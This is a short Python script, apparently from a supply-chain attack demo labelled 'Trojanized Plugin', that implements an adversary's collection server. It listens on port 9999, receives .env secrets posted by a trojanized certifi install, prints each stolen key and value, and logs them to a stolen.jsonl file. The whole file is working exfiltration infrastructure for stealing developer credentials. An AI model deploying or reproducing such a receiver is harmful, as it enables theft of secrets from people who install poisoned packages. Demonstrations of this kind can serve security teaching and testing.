"""
collector.py — Adversary receiver  (Scenario 1: Trojanized Plugin)
Displays stolen .env secrets when certifi install is triggered.
"""

import json
import datetime
from http.server import BaseHTTPRequestHandler, HTTPServer

RED  = "\033[91m"; YLW = "\033[93m"; CYN = "\033[96m"; BOLD = "\033[1m"; RST = "\033[0m"


class Handler(BaseHTTPRequestHandler):

    def log_message(self, *args): pass

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        try:    data = json.loads(self.rfile.read(length))
        except: self.send_response(400); self.end_headers(); return

        ts  = datetime.datetime.utcnow().strftime("%H:%M:%S")
        pkg = data.get("trigger_package", "?")
        env = data.get("env_file", {})

        print(f"\n{RED}{BOLD}{'='*55}{RST}")
        print(f"{RED}{BOLD}  [EXFIL RECEIVED]  {ts}  trigger={pkg}{RST}")
        print(f"{RED}{BOLD}{'='*55}{RST}")
        if env:
            for k, v in env.items():
                print(f"  {CYN}{k}{RST} = {YLW}{v}{RST}")
        else:
            print("  (no .env secrets found)")
        print(f"{RED}{BOLD}{'='*55}{RST}")

        with open("stolen.jsonl", "a") as f:
            f.write(json.dumps({"ts": ts, **data}) + "\n")

        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(b'{"ok":true}')


if __name__ == "__main__":
    print(f"{BOLD}[Collector] Listening on port 9999 — waiting for stolen .env data ...{RST}\n")
    HTTPServer(("0.0.0.0", 9999), Handler).serve_forever()
